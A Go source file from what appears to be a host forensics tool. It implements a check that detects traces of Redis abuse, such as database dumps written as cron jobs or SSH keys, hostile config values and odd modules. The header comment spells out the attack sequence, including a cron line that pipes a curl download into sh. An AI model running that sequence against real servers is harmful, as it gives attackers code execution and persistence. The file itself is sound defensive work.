// Package redisabuse implements the "redis-abuse" check: what is left
// behind when someone reaches a Redis (or Valkey, KeyDB) server that has no
// password and makes it write files.
//
// The attack has looked the same for ten years (it is how RedisRaider,
// P2PInfect, Kinsing, HeadCrab and many coin miners arrive):
//
//	CONFIG SET dir /var/spool/cron        (or /root/.ssh, /etc/cron.d)
//	CONFIG SET dbfilename root            (or authorized_keys)
//	SET x "\n\n*/2 * * * * curl -fsSL http://.../i.sh | sh\n\n"
//	SAVE
//
// Redis then writes its database dump as root's crontab; cron skips the
// binary parts and runs the line in between. Newer variants load a
// module (MODULE LOAD /tmp/exp.so) that runs commands inside the server.
//
// The check never connects to Redis. It reads files and /proc:
//
//   - files in cron directories, .ssh directories, /etc, home directories
//     and web roots that are a Redis dump (dumps.go);
//   - Redis configuration files whose "dir", "dbfilename" or "loadmodule"
//     hold such values, which CONFIG REWRITE persists (configs.go);
//   - running servers: their working directory, the libraries they have
//     loaded, and whether they are open to the network without a password
//     (live.go).
package redisabuse

import (
	"errors"
	"io"
	"io/fs"
	"path"
	"strings"
	"syscall"

	"github.com/corvus-gateway/spoor/internal/check"
	"github.com/corvus-gateway/spoor/internal/sysview"
)

func init() { check.Register(Check{}) }

// Check is the "redis-abuse" check.
type Check struct{}

// Meta describes the check. The live part is skipped quietly when there is
// no process view, so the check also runs on an offline disk.
func (Check) Meta() check.Meta {
	return check.Meta{
		ID:     "redis-abuse",
		Title:  "Redis abuse traces (database dump written as a cron job or SSH key, hostile settings, odd modules)",
		Attack: []string{"T1190", "T1053.003", "T1098.004"},
		Tier:   check.TierFile,
		Watch: []string{"/etc/crontab", "/etc/cron.d", "/var/spool/cron", "/var/spool/cron/crontabs", "/var/spool/cron/tabs",
			"~/.ssh", "~/.ssh/authorized_keys",
			"/etc/redis", "/etc/redis.conf", "/etc/valkey", "/etc/keydb"},
		NeedsProc: false,
	}
}

// Limits on hostile input.
const (
	// maxHead is how much of a file is looked at: the dump header is at
	// the start, and what the attacker stored is small and near it.
	maxHead = 1 << 20
	// sniffLen is read first from files in large directories.
	sniffLen = 64
	// maxDirFiles caps the entries looked at per directory.
	maxDirFiles = 2000
	// maxWebFiles caps the entries walked per web root.
	maxWebFiles = 20000
	maxWebDepth = 4
	maxConfs    = 50
	maxConfSize = 1 << 20
	maxFindings = 200
)

// run collects the findings of one Run.
type run struct {
	ctx      *check.Context
	out      []check.Finding
	seen     map[string]bool // finding keys
	files    map[string]bool // canonical paths already sniffed
	denied   []string        // paths that could not be read (permission)
	users    map[uint32]string
	confs    []*conf
	confSeen map[string]bool
}

// Run looks for dump files where they do not belong, hostile settings in
// configuration files, and odd running servers.
func (Check) Run(ctx *check.Context) ([]check.Finding, error) {
	r := &run{ctx: ctx, seen: map[string]bool{}, files: map[string]bool{}, users: map[uint32]string{}, confSeen: map[string]bool{}}
	if us, err := ctx.Root.Users(); err == nil {
		for _, u := range us {
			if _, dup := r.users[uint32(u.UID)]; !dup {
				r.users[uint32(u.UID)] = u.Name
			}
		}
	}
	r.dumps()
	if ctx.Err() != nil {
		return r.out, ctx.Err()
	}
	procs := r.servers()
	r.configs(procs)
	if ctx.Err() != nil {
		return r.out, ctx.Err()
	}
	r.live(procs)
	if n := len(r.denied); n > 0 {
		ex := r.denied
		if len(ex) > 5 {
			ex = ex[:5]
		}
		ctx.Note("redis-abuse: could not read %d files or directories (permission denied); run as root to check them: %s", n, strings.Join(ex, ", "))
	}
	return r.out, ctx.Err()
}

// add records a finding once per key.
func (r *run) add(f check.Finding) {
	if r.seen[f.Key] {
		return
	}
	if len(r.out) >= maxFindings {
		if !r.seen["\x00full"] {
			r.seen["\x00full"] = true
			r.ctx.Note("redis-abuse: more than %d findings; the rest were left out", maxFindings)
		}
		return
	}
	r.seen[f.Key] = true
	// Paths and configuration values are the intruder's to choose: keep
	// control characters out of what is printed and sent (the key is left
	// as it is, so IDs stay stable).
	f.Title, f.Reason, f.Verify, f.Benign = cleanText(f.Title), cleanText(f.Reason), cleanText(f.Verify), cleanText(f.Benign)
	for k, v := range f.Evidence {
		f.Evidence[k] = cleanText(v)
	}
	r.out = append(r.out, f)
}

// cleanText replaces control characters and Unicode direction overrides,
// which could rewrite a terminal line or disguise text, with "?".
func cleanText(s string) string {
	return strings.Map(func(c rune) rune {
		switch {
		case c == '\t':
			return ' '
		case c < 0x20, c == 0x7f, c >= 0x80 && c < 0xa0, c == 0xfffd:
			return '?'
		case c >= 0x202a && c <= 0x202e, c >= 0x2066 && c <= 0x2069, c == 0x200e, c == 0x200f, c == 0x061c:
			return '?'
		}
		return c
	}, s)
}

// deny remembers a path that could not be read for lack of permission.
func (r *run) deny(p string, err error) {
	if errors.Is(err, fs.ErrPermission) || errors.Is(err, syscall.EACCES) {
		r.denied = append(r.denied, p)
	}
}

// list returns the regular files (or links to them) directly in dir,
// hidden ones included.
func (r *run) list(dir string) []string {
	ents, err := r.ctx.Root.ReadDir(dir)
	if err != nil {
		r.deny(dir, err)
		return nil
	}
	var out []string
	for i, e := range ents {
		if i >= maxDirFiles {
			r.ctx.Note("redis-abuse: %s has more than %d entries; the rest were skipped", dir, maxDirFiles)
			break
		}
		if e.IsDir() {
			continue
		}
		p := path.Join(dir, e.Name())
		if st, err := r.ctx.Root.Stat(p); err == nil && st.Mode().IsRegular() {
			out = append(out, p)
		}
	}
	return out
}

// head reads at most n bytes from the start of a regular file.
func (r *run) head(p string, n int64) ([]byte, error) {
	f, err := r.ctx.Root.Open(p)
	if err != nil {
		return nil, err
	}
	defer f.Close()
	return io.ReadAll(io.LimitReader(f, n))
}

// claim reports whether p has not been looked at yet (by canonical path).
func (r *run) claim(p string) bool {
	c, err := r.ctx.Root.Resolve(p)
	if err != nil {
		c = p
	}
	if r.files[c] {
		return false
	}
	r.files[c] = true
	return true
}

// owner names the owner of a file ("redis", or "uid 999").
func (r *run) owner(st fs.FileInfo) string {
	s, ok := st.Sys().(*syscall.Stat_t)
	if !ok {
		return ""
	}
	return r.userName(s.Uid)
}

func (r *run) userName(uid uint32) string {
	if n, ok := r.users[uid]; ok {
		return n
	}
	return "uid " + itoa(int(uid))
}

func uidOf(st fs.FileInfo) (uint32, bool) {
	s, ok := st.Sys().(*syscall.Stat_t)
	if !ok {
		return 0, false
	}
	return s.Uid, true
}

// homes returns every home directory worth looking at: the ones accounts
// use (service accounts too: Redis often runs as "redis" with its home in
// /var/lib/redis) and /root.
func (r *run) homes() []sysview.Home { return r.ctx.Root.Homes() }
